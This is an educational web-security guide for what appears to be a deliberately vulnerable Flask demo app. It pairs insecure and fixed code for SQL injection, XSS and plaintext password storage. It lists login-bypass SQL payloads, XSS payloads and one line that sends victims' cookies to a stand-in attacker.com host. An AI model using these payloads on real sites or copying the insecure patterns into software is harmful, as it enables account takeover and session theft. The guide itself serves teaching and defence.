# 🔒 Security Vulnerabilities & Mitigations Guide

## Table of Contents
1. [SQL Injection](#sql-injection)
2. [Cross-Site Scripting (XSS)](#cross-site-scripting-xss)
3. [Insecure Password Storage](#insecure-password-storage)
4. [Additional Security Considerations](#additional-security-considerations)

---

## SQL Injection

### 🔴 Vulnerable Implementation (SECURITY_MODE = False)

**Location**: `Flask.py` - Login function (lines 93-98)

```python
query = f"SELECT * FROM users WHERE username = '{username}' OR 1=1 -- ' AND password = '{password}'"
cursor.execute(query)
```

**The Problem:**
- User input is directly concatenated into the SQL query
- Attackers can inject malicious SQL code
- The `OR 1=1 --` payload bypasses authentication

**Attack Examples:**
```
Username: admin' OR 1=1 --
Password: anything

Username: ' OR '1'='1
Password: ' OR '1'='1

Username: admin'--
Password: (empty)
```

**What Happens:**
```sql
-- Original intended query:
SELECT * FROM users WHERE username = 'admin' AND password = 'password123'

-- Injected query:
SELECT * FROM users WHERE username = 'admin' OR 1=1 --' AND password = ''
-- The -- comments out the rest, and 1=1 is always true
```

### ✅ Secure Implementation (SECURITY_MODE = True)

**Location**: `Flask.py` - Login function (lines 89-91)

```python
password_hashed = hashlib.sha256(password.encode()).hexdigest()
cursor.execute('SELECT * FROM users WHERE username = %s AND password = %s', (username, password_hashed))
```

**The Solution:**
- Uses parameterized queries (prepared statements)
- Database driver handles escaping automatically
- User input is treated as data, not code

**Why It Works:**
- The `%s` placeholders ensure input is properly escaped
- Even if user enters `' OR 1=1 --`, it's treated as a literal string
- The database searches for a user with that exact username

---

## Cross-Site Scripting (XSS)

### 🔴 Vulnerable Implementation (SECURITY_MODE = False)

**Location**: `templates/comments.html` (lines with `{{ comment[2]|safe }}`)

```html
<!-- Vulnerable: Renders HTML without escaping -->
<p>{{ comment[2]|safe }}</p>
```

**The Problem:**
- The `|safe` filter tells Jinja2 not to escape HTML
- User-submitted content is rendered as HTML
- Malicious JavaScript can execute in victims' browsers

**Attack Examples:**
```html
<script>alert('XSS!');</script>
<script>document.location='http://attacker.com/steal.php?cookie='+document.cookie</script>
<img src=x onerror="alert('XSS')">
<svg onload="alert('XSS')">
```

**Impact:**
- Cookie theft (session hijacking)
- Keylogging
- Phishing attacks
- Website defacement
- Malware distribution

### ✅ Secure Implementation (SECURITY_MODE = True)

**Location**: `templates/comments.html`

```html
<!-- Secure: Auto-escapes HTML -->
<p>{{ comment[2] }}</p>
```

**The Solution:**
- Removes the `|safe` filter
- Jinja2 automatically escapes HTML characters
- JavaScript code is displayed as text, not executed

**What Gets Escaped:**
```
< becomes &lt;
> becomes &gt;
& becomes &amp;
" becomes &quot;
' becomes &#x27;
```

**Result:**
```html
<!-- User input: <script>alert('XSS')</script> -->
<!-- Rendered as: &lt;script&gt;alert('XSS')&lt;/script&gt; -->
<!-- Displayed as text: <script>alert('XSS')</script> -->
<!-- Not executed! -->
```

---

## Insecure Password Storage

### 🔴 Vulnerable Implementation (SECURITY_MODE = False)

**Location**: `Flask.py` - Register function (line 71)

```python
password_hashed = password  # Stores plaintext!
cursor.execute('INSERT INTO users (username, password) VALUES (%s, %s)', (username, password_hashed))
```

**The Problem:**
- Passwords stored in plaintext in database
- If database is compromised, all passwords are exposed
- No protection against database breaches

**Risks:**
```
Database dump example:
| id | username | password    |
|----|----------|-------------|
| 1  | admin    | admin123    |  ← Visible plaintext!
| 2  | john     | mypassword  |  ← No protection!
```

### ✅ Secure Implementation (SECURITY_MODE = True)

**Location**: `Flask.py` - Register function (line 69)

```python
password_hashed = hashlib.sha256(password.encode()).hexdigest()
cursor.execute('INSERT INTO users (username, password) VALUES (%s, %s)', (username, password_hashed))
```

**The Solution:**
- Passwords hashed using SHA-256
- Original passwords cannot be retrieved from hash
- Even with database access, passwords are protected

**How It Works:**
```python
# User password: "admin123"
# Hashed: "240be518fabd2724ddb6f04eeb1da5967448d7e831c08c8fa822809f74c720a9"

# Stored in database:
| id | username | password                                                         |
|----|----------|------------------------------------------------------------------|
| 1  | admin    | 240be518fabd2724ddb6f04eeb1da5967448d7e831c08c8fa822809f74c720a9 |
```

**Note for Production:**
- SHA-256 alone is not ideal for passwords
- Use bcrypt, scrypt, or Argon2 instead
- Add salt to prevent rainbow table attacks
- Use multiple iterations (key stretching)

**Better Production Example:**
```python
import bcrypt

# Hashing
password_hashed = bcrypt.hashpw(password.encode(), bcrypt.gensalt())

# Verification
if bcrypt.checkpw(password.encode(), stored_hash):
    print("Password correct!")
```

---

## Additional Security Considerations

### Session Management

**Current Implementation:**
```python
app.secret_key = 'your_secret_key'  # Should be random and secret!
```

**Recommendations:**
- Generate a random secret key
- Store in environment variables, not in code
- Use secure session cookies (httponly, secure flags)

**Better Approach:**
```python
import os
app.secret_key = os.environ.get('SECRET_KEY') or os.urandom(24)
app.config.update(
    SESSION_COOKIE_HTTPONLY=True,
    SESSION_COOKIE_SECURE=True,  # Only over HTTPS
    SESSION_COOKIE_SAMESITE='Lax'
)
```

### CSRF Protection

**Missing in Demo:**
- No CSRF tokens in forms
- Forms can be submitted from external sites

**Production Fix:**
```python
from flask_wtf.csrf import CSRFProtect
csrf = CSRFProtect(app)
```

### Input Validation

**Recommendations:**
- Validate all user input on server side
- Check length limits
- Whitelist allowed characters
- Validate email formats
- Check password strength

**Example:**
```python
import re

def validate_username(username):
    if not re.match("^[a-zA-Z0-9_]{3,20}$", username):
        return False
    return True

def validate_password_strength(password):
    if len(password) < 8:
        return False
    if not re.search("[a-z]", password):
        return False
    if not re.search("[A-Z]", password):
        return False
    if not re.search("[0-9]", password):
        return False
    return True
```

### Rate Limiting

**Missing in Demo:**
- No protection against brute force attacks
- Login attempts not limited

**Production Fix:**
```python
from flask_limiter import Limiter

limiter = Limiter(app, key_func=lambda: request.remote_addr)

@app.route('/login', methods=['POST'])
@limiter.limit("5 per minute")
def login():
    # Login logic
```

### HTTPS

**Production Requirement:**
- Always use HTTPS in production
- Prevents man-in-the-middle attacks
- Protects credentials in transit

### Error Handling

**Recommendations:**
- Don't expose sensitive error messages
- Log errors securely
- Show generic error messages to users

**Current Demo (Bad):**
```python
error_message = "Lỗi SQL: " + str(e)  # Exposes internal details!
```

**Production (Good):**
```python
import logging
logging.error(f"Database error: {str(e)}")
error_message = "An error occurred. Please try again later."
```

---

## Testing Checklist

### SQL Injection Tests
- [ ] Try `' OR 1=1 --` in login
- [ ] Try `admin'--` in username
- [ ] Try `' UNION SELECT * FROM users --`
- [ ] Verify parameterized queries prevent injection

### XSS Tests
- [ ] Post `<script>alert('XSS')</script>` in comments
- [ ] Try `<img src=x onerror="alert('XSS')">`
- [ ] Test `<svg onload="alert('XSS')">`
- [ ] Verify HTML escaping works

### Password Security Tests
- [ ] Check database for plaintext passwords (vulnerable mode)
- [ ] Verify hashed passwords (secure mode)
- [ ] Test password verification works correctly
- [ ] Check if hash is salted (production recommendation)

---

## Resources for Learning

### OWASP (Open Web Application Security Project)
- [OWASP Top 10](https://owasp.org/www-project-top-ten/)
- [SQL Injection](https://owasp.org/www-community/attacks/SQL_Injection)
- [XSS](https://owasp.org/www-community/attacks/xss/)
- [Password Storage Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html)

### Practice Platforms
- [OWASP WebGoat](https://owasp.org/www-project-webgoat/)
- [HackTheBox](https://www.hackthebox.eu/)
- [PortSwigger Web Security Academy](https://portswigger.net/web-security)
- [TryHackMe](https://tryhackme.com/)

### Books
- "The Web Application Hacker's Handbook" by Dafydd Stuttard
- "OWASP Testing Guide"
- "Tangled Web" by Michal Zalewski

---

## Disclaimer

This security guide is for educational purposes. The vulnerable implementations
shown are intentionally insecure to demonstrate attack vectors. Never use
vulnerable code in production environments.

**Remember**: Security is not a one-time task but an ongoing process. Stay
updated with the latest security practices and vulnerabilities!

🔒 **Stay Safe, Code Secure!** 🔒
